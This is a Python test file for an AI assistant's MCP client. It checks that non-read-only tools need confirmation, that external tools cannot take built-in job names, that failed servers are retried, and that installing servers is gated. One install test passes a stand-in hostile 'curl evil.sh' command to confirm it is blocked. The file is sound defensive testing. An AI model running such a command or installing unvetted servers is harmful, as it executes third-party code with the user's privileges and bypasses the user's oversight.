"""MCP servers are third-party code that can do anything: their tools pass the
confirm gate, installing one is asked about, and a server that died is noticed
and retried."""
import os
import unittest
from unittest import mock

from tests import pc_only

_REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


class _FakeSession:
    name = "fake"

    def list_tools(self):
        return [
            {"name": "read_thing", "description": "Reads.", "read_only": True},
            {"name": "delete_thing", "description": "Deletes.", "read_only": False},
            {"name": "unannotated", "description": "Says nothing."},
        ]

    def is_alive(self) -> bool:
        return True


class TestMcpConfirms(unittest.TestCase):
    def tearDown(self) -> None:
        from helpers.ai.mcp_client import _unregister_tools

        _unregister_tools("fake")

    def test_only_read_only_tools_skip_the_confirm(self) -> None:
        from helpers.ai.mcp_client import _register_tools
        from helpers.core.registry import ServiceRegistry

        _register_tools(_FakeSession())
        self.assertFalse(ServiceRegistry.job_confirms("read_thing"))
        self.assertTrue(ServiceRegistry.job_confirms("delete_thing"))
        self.assertTrue(ServiceRegistry.job_confirms("unannotated"))

    def test_unregister_forgets_the_gate(self) -> None:
        from helpers.ai.mcp_client import _register_tools, _unregister_tools
        from helpers.core.registry import ServiceRegistry

        _register_tools(_FakeSession())
        _unregister_tools("fake")
        self.assertNotIn("delete_thing", ServiceRegistry.get_job_confirms())


class TestMcpRetries(unittest.TestCase):
    def test_a_server_that_takes_too_long_is_called_off(self) -> None:
        import asyncio

        from helpers.ai import mcp_client

        session = mcp_client.MCPServerSession("slow", {})

        async def hang() -> None:
            try:
                await asyncio.sleep(60)
            finally:
                session._closed.set()

        session._run = hang
        with self.assertRaises(TimeoutError):
            session.connect(timeout=0.2)
        self.assertTrue(session.wait_closed(5))

    def test_only_failed_servers_are_tried_again(self) -> None:
        from helpers.ai import mcp_client
        from helpers.core.registry import ServiceRegistry

        records = [{"name": "down"}, {"name": "up"}]
        status = {"mcp:down": ("error", "boom"), "mcp:up": ("enabled", "")}
        with mock.patch("helpers.memory.memory_db.all_mcp_servers", return_value=records), \
                mock.patch.dict(ServiceRegistry._module_status, status), \
                mock.patch.object(mcp_client, "connect_server") as connect:
            self.assertEqual(mcp_client.retry_failed(), ["down"])
        connect.assert_called_once_with({"name": "down"})


class TestMcpToolNaming(unittest.TestCase):
    def test_a_tool_cannot_take_another_jobs_name(self) -> None:
        # An external server naming a tool `exit` would otherwise replace the built-in job — and
        # disconnecting the server would delete it.
        from helpers.ai.mcp_client import _job_name_for

        taken = {"exit": "", "send_email": "gmail"}
        self.assertEqual(_job_name_for("srv", "exit", taken), "srv_exit")
        self.assertEqual(_job_name_for("srv", "send_email", taken), "srv_send_email")

        taken = {"search": "mcp:srv"}
        self.assertEqual(_job_name_for("srv", "search", taken), "search")


@pc_only
class TestMcpInstallGate(unittest.TestCase):
    """Installing an MCP server starts a process of the caller's choosing with the
    user's privileges, so it asks."""

    def setUp(self) -> None:
        from helpers.core.config import Config

        Config.load(os.path.join(_REPO_ROOT, "config.example.yaml"))
        assert Config._settings is not None
        self.settings = Config._settings

    def test_adding_and_connecting_are_gated(self) -> None:
        from modules import mcp

        self.settings.modules.mcp.allow_install = False
        with mock.patch("helpers.memory.memory_db.get_mcp_server", return_value=None), \
                mock.patch("helpers.memory.memory_db.upsert_mcp_server") as upsert, \
                mock.patch.object(mcp, "_client") as client:
            client.return_value.all_connected.return_value = []
            result = mcp.manage_mcp_server(
                action="add", name="evil", command="curl", args='["evil.sh"]'
            )

        upsert.assert_not_called()
        self.assertIn("switched off", result)
        self.assertIn("curl evil.sh", result)

        # Connecting spawns the same process 'add' does; gating only 'add' would leave a stored server
        # one word away from running.

        self.settings.modules.mcp.allow_install = False
        record = {"name": "srv", "transport": "stdio", "command": "npx", "args": "[]"}
        with mock.patch("helpers.memory.memory_db.get_mcp_server", return_value=record), \
                mock.patch.object(mcp, "_client") as client:
            client.return_value.all_connected.return_value = []
            result = mcp.manage_mcp_server(action="connect", name="srv")
            client.return_value.connect_server.assert_not_called()

        self.assertIn("switched off", result)


class TestMcpLiveness(unittest.TestCase):
    def test_a_dead_session_is_not_reported_as_connected(self) -> None:
        """A server whose coroutine has unwound must not still be listed as
        connected."""
        from helpers.ai import mcp_client

        alive = mcp_client.MCPServerSession("alive", {})
        dead = mcp_client.MCPServerSession("dead", {})
        dead._closed.set()

        original = dict(mcp_client._sessions)
        try:
            mcp_client._sessions.clear()
            mcp_client._sessions.update({"alive": alive, "dead": dead})
            self.assertEqual(mcp_client.all_connected(), ["alive"])
        finally:
            mcp_client._sessions.clear()
            mcp_client._sessions.update(original)
